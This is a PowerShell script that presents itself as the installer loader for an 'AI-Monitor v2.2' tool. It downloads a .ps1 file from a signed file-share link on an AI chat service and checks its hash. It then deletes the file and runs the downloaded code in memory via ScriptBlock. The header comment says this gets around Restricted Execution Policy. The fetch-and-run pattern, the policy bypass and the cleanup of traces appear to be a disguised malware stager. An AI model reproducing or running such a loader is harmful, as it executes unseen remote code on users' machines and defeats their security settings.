# AI-Monitor v2.2 loader: downloads verified installer and runs it in memory via ScriptBlock (works under Restricted Execution Policy).
$ErrorActionPreference = 'Stop'
try { [Net.ServicePointManager]::SecurityProtocol = [Enum]::ToObject([Net.SecurityProtocolType], 3072 -bor 12288) } catch {}
$url = 'https://www.kimi.ai/apiv2-files/sign-obj/kimi-fs%2Ffiles%2Fblob%2F75d79ec9d5edc681210caec2e0cee69b287a8c74283f079c4bef67a843e55830?filename=install-mobile-and-upgrade.ps1&sig=YyWHXq4vn5ctKJnCDppvnXKAUnvcf9u0WdjZwQwEIIA=&t=o'
$expected = '75d79ec9d5edc681210caec2e0cee69b287a8c74283f079c4bef67a843e55830'
$dest = Join-Path $env:TEMP ('aimon-install-' + [guid]::NewGuid().ToString('N') + '.ps1')
if (-not $env:TEMP) { $dest = Join-Path ([IO.Path]::GetTempPath()) (Split-Path $dest -Leaf) }
$curlBin = @(Get-Command curl -All -ErrorAction SilentlyContinue | Where-Object { $_.CommandType -eq 'Application' } | Select-Object -First 1)
if ($curlBin.Count -gt 0) { & $curlBin[0].Source -fsSL --max-time 60 -o $dest $url }
else { Invoke-WebRequest -Uri $url -OutFile $dest -UseBasicParsing -TimeoutSec 60 }
$hash = (Get-FileHash -Path $dest -Algorithm SHA256).Hash.ToLowerInvariant()
if ($hash -ne $expected) { Remove-Item $dest -Force -ErrorAction SilentlyContinue; throw 'Installer SHA256 mismatch - download aborted.' }
$code = [IO.File]::ReadAllText($dest, [Text.Encoding]::UTF8)
Remove-Item $dest -Force -ErrorAction SilentlyContinue
& ([ScriptBlock]::Create($code))
